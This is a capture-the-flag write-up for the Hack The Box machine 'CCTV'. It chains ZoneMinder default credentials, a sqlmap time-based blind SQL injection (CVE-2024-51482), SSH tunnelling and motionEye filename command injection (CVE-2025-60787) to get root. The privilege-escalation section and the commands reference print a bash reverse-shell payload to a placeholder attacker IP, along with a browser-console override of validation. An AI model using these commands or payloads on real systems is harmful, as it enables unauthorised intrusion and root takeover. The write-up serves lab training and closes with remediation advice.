---
title: "CCTV"
date: 2026-08-01
tags: [linux, web, zoneminder, sqli, CVE-2024-51482, motioneye, CVE-2025-60787, ssh-tunneling, command-injection]
difficulty: easy
platform: HTB
description: "Default credentials on an exposed ZoneMinder console lead to a blind SQL injection (CVE-2024-51482) that dumps a crackable hash for SSH. Root comes from a loopback-bound motionEye reached over an SSH tunnel, where a filename field is passed unsanitised to a Motion daemon running as root (CVE-2025-60787)."
summary: "Blind SQL injection in ZoneMinder, then a motionEye filename field that runs as root"
featured: true
scene: camera
chain: ["Default creds", "Blind SQLi", "SSH", "motionEye", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | CCTV |
| **OS** | Linux (Ubuntu 24.04) |
| **Difficulty** | Easy |
| **Release** | 2026-03-07 |
| **Status** | Retired |
| **Starting Creds** | None |

## TL;DR

- Port 80 serves a CCTV landing page with ZoneMinder v1.37.63 at `/zm/`, accessible with default `admin:admin`
- CVE-2024-51482: the `tid` parameter on ZoneMinder's event tag removal endpoint is concatenated into SQL unsanitised. Time-based blind injection dumps `zm.Users`
- Crack `mark`'s bcrypt hash and SSH in
- `ss -tlnp` shows two services bound to loopback: motionEye on `8765` and the Motion control API on `7999`. SSH local port forward reaches motionEye, whose stored admin hash works as the password and sits readable in `/etc/motioneye/motion.conf`
- CVE-2025-60787: the Image File Name field is passed to Motion's config without sanitisation. Motion runs as root, so the filename executes as root

## Tools Used

`nmap`, `curl`, `sqlmap`, `ssh`, `netcat`, browser devtools

## Setup / Notes

```bash
echo "10.129.x.x cctv.htb" | sudo tee -a /etc/hosts
```

ZoneMinder session cookies expire quickly. I had to get a fresh one right before every sqlmap run, because with an old one every request returns a 401.

---

## Recon

```bash
nmap -sCV -p- -T4 10.129.x.x -oN cctv_full.txt
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 76:1d:73:98:fa:05:f7:0b:04:c2:3b:c4:7d:e6:db:4a (ECDSA)
|_  256 e3:9b:38:08:9a:d7:e9:d1:94:11:ff:50:80:bc:f2:59 (ED25519)
80/tcp open  http    Apache httpd 2.4.58
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: SecureVision CCTV & Security Solutions
```

Two ports, and I had no login for SSH. So the whole foothold had to come out of the web application. The page title is only decoration, the real target is ZoneMinder at `/zm/`.

---

## Enumeration

### ZoneMinder default credentials

`http://cctv.htb/zm/` shows a ZoneMinder login. Before looking for a bug I tried the default login, and `admin:admin` works. I did the same with `curl`, because I needed the session cookie later.

```bash
curl -s -c cookies.txt -X POST "http://cctv.htb/zm/index.php" \
  -d "view=login&action=login&username=admin&password=admin" \
  -L -o /dev/null
grep ZMSESSID cookies.txt
```

`-L` is required. ZoneMinder redirects on successful login, and stopping at the redirect hands back a session token for an unauthenticated session that looks valid.

> The login form uses `username` and `password`, not `user` and `pass`. Wrong field names still return a cookie, just an unauthenticated one. Every downstream request then 401s and the failure reads like session expiry rather than a bad login.

![ZoneMinder console showing v1.37.63](/images/writeups/cctv/zoneminder-console.png)

The version sits in the top right of the console: `v1.37.63`. That number decides which advisory applies. It is past the CVE-2023-26035 patch boundary at 1.37.33, so unauthenticated RCE is off the table, but it falls inside the CVE-2024-51482 range at or below 1.37.64.

### Two services that only listen on the inside

I found these later, after I got SSH access as `mark`. I put them here to keep the enumeration together.

```bash
ss -tlnp
```

```
State   Recv-Q  Send-Q  Local Address:Port
LISTEN  0       128     127.0.0.1:7999
LISTEN  0       128     127.0.0.1:8765
LISTEN  0       128     0.0.0.0:22
LISTEN  0       128     0.0.0.0:80
```

- `127.0.0.1:8765` motionEye web frontend
- `127.0.0.1:7999` Motion HTTP control API

Neither appeared in the external scan. Loopback binding is a deliberate exposure decision, and it means the service behind it was almost certainly written assuming only trusted local callers.

---

## Foothold → ZoneMinder blind SQLi (CVE-2024-51482)

### Why it's vulnerable

The advisory ([GHSA-qm8h-3xvf-m7j3](https://github.com/ZoneMinder/zoneminder/security/advisories/GHSA-qm8h-3xvf-m7j3)) points at `web/ajax/event.php`, where the `tid` value is taken from `$_REQUEST` and concatenated straight into a SQL query with no parameterisation and no type coercion.

Nothing about the endpoint is exotic. It is an authenticated AJAX handler for removing a tag from an event, which is exactly the kind of small internal route that tends to skip the framework's query builder because it only ever handles an integer. The default credentials are what make it reachable, so the two findings compound: neither is critical alone.

The injection is blind. No query output is reflected in the response, so extraction has to come from a side channel, in this case response timing via `SLEEP()`.

### Extraction

Fresh session first:

```bash
curl -s -c cookies.txt -X POST "http://cctv.htb/zm/index.php" \
  -d "view=login&action=login&username=admin&password=admin" -L -o /dev/null

SESS=$(grep ZMSESSID cookies.txt | awk '{print $NF}')
echo "[*] Session: $SESS"
```

Every character costs time, so I asked for the usernames first:

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' \
  --cookie="ZMSESSID=$SESS" \
  -p tid \
  --dbms=MySQL \
  --technique=T \
  --time-sec=3 \
  --sql-query="SELECT Username FROM zm.Users" \
  --batch --no-cast --threads=3
```

```
[*] retrieved: admin
[*] retrieved: mark
```

`--technique=T` restricts sqlmap to time-based only. Boolean detection misfired against this query structure, and letting sqlmap try everything wastes requests on techniques that will not land. `--no-cast` avoids a CAST wrapper that breaks extraction here.

`mark` was the only name besides `admin`, so I went after that one hash:

```bash
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' \
  --cookie="ZMSESSID=$SESS" \
  -p tid \
  --dbms=MySQL \
  --technique=T \
  --time-sec=3 \
  --sql-query="SELECT Password FROM zm.Users WHERE Username='mark'" \
  --batch --threads=3 --no-cast --tamper=between
```

```
Parameter: tid (GET)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: tid=1 AND (SELECT 9652 FROM (SELECT(SLEEP(5)))yTcU)

[*] retrieved: $2y$10$<redacted>
```

A time-based channel is slow. Every character takes several requests, and each hit waits three seconds. A bcrypt hash has 60 characters, so I asked for the usernames first and then for exactly one hash.

I cracked the hash offline and tried the password on SSH:

```bash
ssh mark@cctv.htb
```

```
mark@cctv:~$ id
uid=1000(mark) gid=1000(mark) groups=1000(mark),24(cdrom),30(dip),46(plugdev)
```

---

## Post-Exploitation

`mark` has no sudo and no docker group.

```bash
ls -la /opt/
```

```
drwx--x--x  4 root root 4096 Mar  2 09:49 containerd
drwxr-xr-x  3 root root 4096 Mar  2 09:49 video
```

```bash
cat /opt/video/backups/server.log
```

```
Authorization as sa_mark successful. Command issued: disk-info. Outcome: success. 2026-03-07 19:33:04
Authorization as sa_mark successful. Command issued: status. Outcome: success. 2026-03-07 19:35:05
```

`sa_mark` authenticates to something and issues `disk-info` and `status`. I found no way from `mark` to `sa_mark`, and `/home/sa_mark` is not readable, so I left it there.

### SSH tunnel to motionEye

motionEye only listens on loopback, so it cannot be reached directly. A local port forward maps it onto the attack box:

```bash
ssh -N -L 9765:127.0.0.1:8765 mark@cctv.htb
```

`-N` opens no remote shell, since the connection exists only to carry the forward. The tunnel terminates on the target and connects to `127.0.0.1:8765` from the target's perspective, which is why a service bound to loopback is reachable at all.

After that I could open motionEye at `http://127.0.0.1:9765`.

### A hash that works as a password

```bash
cat /etc/motioneye/motion.conf
```

```
# @admin_username admin
# @admin_password 989c5a8ee87a0e9521ec81a79187d162109282f0
# @normal_username user
# @normal_password
```

`@admin_password` is a SHA1 hash: motionEye hashes the password before it saves it. Normally I would have to crack that. But at login motionEye accepts two things, the real password and the stored value itself. So I could type these 40 characters into the login form as they are.

![motionEye login page](/images/writeups/cctv/motioneye-login.png)

---

## Privilege Escalation → motionEye Image File Name RCE (CVE-2025-60787)

### Why it works

motionEye is a web frontend that writes configuration for the Motion daemon and restarts it. The Image File Name field becomes a filename template in Motion's config, and Motion expands that template through a shell when saving a snapshot ([GHSA-j945-qm58-4gjx](https://github.com/advisories/GHSA-j945-qm58-4gjx)). Shell metacharacters in the field are therefore executed, not stored.

Two things turn that into root. First, the only validation on the field is client-side, running in the browser, on the attacker's machine. Second, Motion runs as root, so the injected command inherits root directly. There is no intermediate account and no second escalation step.

The pattern is worth naming: a value crosses from a configuration UI into a daemon's config file and then into a shell expansion, and the check that was supposed to stop it lives on the wrong side of the trust boundary.

### Put a command in the filename

**1.** With motionEye open at `http://127.0.0.1:9765`, disable the client-side validator from the browser console:

```javascript
configUiValid = function() { return true; };
```

Overriding the function globally means every field stops being validated, including the one the UI would otherwise reject.

**2.** In the camera settings panel, under **Still Images**:

- **Capture mode:** `Interval Snapshots`
- **Snapshot Interval:** `10`
- **Image File Name:**

```
$(bash -i >& /dev/tcp/10.10.x.x/4444 0>&1).%Y-%m-%d-%H-%M-%S
```

The trailing timestamp pattern keeps the value looking like a filename template so the config still parses.

![motionEye Still Images section with payload in Image File Name field](/images/writeups/cctv/motioneye-still-images.png)

**3.** Start the listener, then click **Apply**:

```bash
nc -lvnp 4444
```

Motion restarts with the new config and fires on the first snapshot interval.

```
Listening on 0.0.0.0 4444
Connection received on 10.129.x.x 42230
bash: cannot set terminal process group (8226): Inappropriate ioctl for device
bash: no job control in this shell
root@cctv:/etc/motioneye# id
uid=0(root) gid=0(root) groups=0(root)
```

The shell lands in `/etc/motioneye`, the daemon's working directory.

```bash
cat /home/sa_mark/user.txt
cat /root/root.txt
```

---

## Lessons Learned

- **Check form field names before scripting a login.** `username`/`password` against `user`/`pass` still returns a cookie, just an unauthenticated one. Everything downstream then 401s and the failure reads like session expiry rather than a bad login. Confirm the session is authenticated before blaming the exploit.
- **Try a stored hash as the password first.** motionEye accepts the value from its own config file at login. Thirty seconds of trying beats an hour of cracking.
- **Narrow sqlmap when the channel is slow.** `--technique=T` skips detection methods that misfire on the query structure, and `--no-cast` avoids a wrapper that breaks extraction. Pull usernames first, then one targeted hash. Time-based extraction of a full table is not a plan.
- **Client-side validation lives on the attacker's machine.** One line in the console removes it. Any field validated only in the browser should be treated as unvalidated.
- **`ss -tlnp` on every foothold.** Loopback-bound services are invisible to the external scan and are usually the ones written assuming a trusted caller. That assumption is what an SSH forward breaks.
- **Check what user a daemon runs as before judging an injection.** The same filename injection against a service running as a low-privileged user would have been a lateral step. Against root it is the whole privesc.

If this were a real network, I would advise the owner to:

- Change the default ZoneMinder password, and update ZoneMinder to 1.37.65 or later
- Update motionEye to 0.43.1b5 or later
- Run Motion as its own user, so a mistake in one field does not give root
- Use a different password for SSH than for the camera software

---

## Commands Reference

```bash
# Setup
echo "10.129.x.x cctv.htb" | sudo tee -a /etc/hosts

# Recon
nmap -sCV -p- -T4 10.129.x.x -oN cctv_full.txt

# Session
curl -s -c cookies.txt -X POST "http://cctv.htb/zm/index.php" \
  -d "view=login&action=login&username=admin&password=admin" -L -o /dev/null
SESS=$(grep ZMSESSID cookies.txt | awk '{print $NF}')

# Foothold (CVE-2024-51482)
sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' \
  --cookie="ZMSESSID=$SESS" -p tid --dbms=MySQL --technique=T --time-sec=3 \
  --sql-query="SELECT Username FROM zm.Users" --batch --no-cast --threads=3

sqlmap -u 'http://cctv.htb/zm/index.php?view=request&request=event&action=removetag&tid=1' \
  --cookie="ZMSESSID=$SESS" -p tid --dbms=MySQL --technique=T --time-sec=3 \
  --sql-query="SELECT Password FROM zm.Users WHERE Username='mark'" \
  --batch --threads=3 --no-cast --tamper=between

ssh mark@cctv.htb

# Post-ex
ss -tlnp
cat /opt/video/backups/server.log
cat /etc/motioneye/motion.conf
ssh -N -L 9765:127.0.0.1:8765 mark@cctv.htb

# Privesc (CVE-2025-60787)
nc -lvnp 4444
# Browser console: configUiValid = function() { return true; };
# Image File Name: $(bash -i >& /dev/tcp/10.10.x.x/4444 0>&1).%Y-%m-%d-%H-%M-%S
```

---

## References

- [CVE-2024-51482, ZoneMinder blind SQLi (GHSA-qm8h-3xvf-m7j3)](https://github.com/ZoneMinder/zoneminder/security/advisories/GHSA-qm8h-3xvf-m7j3)
- [BwithE/CVE-2024-51482 PoC](https://github.com/BwithE/CVE-2024-51482)
- [CVE-2025-60787, motionEye Image File Name RCE (GHSA-j945-qm58-4gjx)](https://github.com/advisories/GHSA-j945-qm58-4gjx)
- [ZoneMinder GitHub](https://github.com/ZoneMinder/zoneminder)
- [motionEye GitHub](https://github.com/motioneye-project/motioneye), with [the login check in version 0.43.1b4](https://github.com/motioneye-project/motioneye/blob/0.43.1b4/motioneye/handlers/base.py)
